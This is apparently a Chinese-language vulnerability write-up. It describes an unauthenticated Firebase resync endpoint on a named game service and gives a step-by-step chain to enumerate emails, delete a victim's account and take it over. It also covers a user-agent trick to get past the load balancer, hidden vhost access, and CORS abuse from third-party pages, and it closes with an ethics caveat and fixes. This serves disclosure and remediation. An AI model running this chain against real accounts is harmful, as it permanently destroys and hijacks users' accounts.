## 判据
- 暴露的 `/xxx/integration/firebase/resync` 类端点：POST、无认证头、body 仅 {"email":"..."}。
- 三态响应 = 可利用信号：
  * 200 {"resolved":true}   → Firebase 有账号但业务库无玩家记录 → 账号被永久删除
  * 200 {"resolved":false}  → 已有业务记录（不受影响，安全对照）
  * 500 auth/user-not-found → Firebase 无此邮箱
- Firebase Web apiKey 从 `GET /player/session/authconfig?userType=<role>` 免认证取得。

## 利用链（全部可用自建邮箱验证）
1. identitytoolkit accounts:signUp?key=<key> 用受害者密码建孤儿账号 → localId_A（模拟注册中断）
2. signInWithPassword 原密码 → 200（账号存活基线）
3. 无认证 POST /resync {"email":victim} → 200 {"resolved":true}（删除）
4. signInWithPassword → 400 INVALID_LOGIN_CREDENTIALS
5. 再 resync → 500 auth/user-not-found
6. 同邮箱+攻击者密码重 signUp → 200 全新 localId_B（EMAIL_EXISTS 则未删除）
7. 业务注册端点（本例 /player/account/register，authKey=idToken_B，attribution.raw.url 必填缺失则 500 REGISTER_FAILED）→ 201
8. 会话端点（/player/session/open，authenticationMethod=firebase，firebaseToken=idToken_B）→ sessionToken
9. 带 Bearer 调 /player/account → 200，身份归属攻击者；受害者重 signUp → EMAIL_EXISTS 永久锁死

## 坑
- 隐藏 vhost 无 DNS：curl --resolve play.peakplay.com:443:<ALB_IP> + Host: api.peakplay.com
- curl 默认 UA 被 ALB 403，必须带浏览器 UA；业务请求需 Site-Domain 头（缺失 400 Malformed）
- CORS 预检 ACAO:* + 允许 site-domain 头 → 任意第三方页面可代受害者触发删除（浏览器侧放大）
- 伦理红线：只对自建测试邮箱执行删除；对任何可能存在的真实邮箱调 resync 都可能真的删掉真实用户

## 修复方向
integration/* 纳入认证；孤儿清理改异步审核+CORS 收紧+响应归一化消枚举。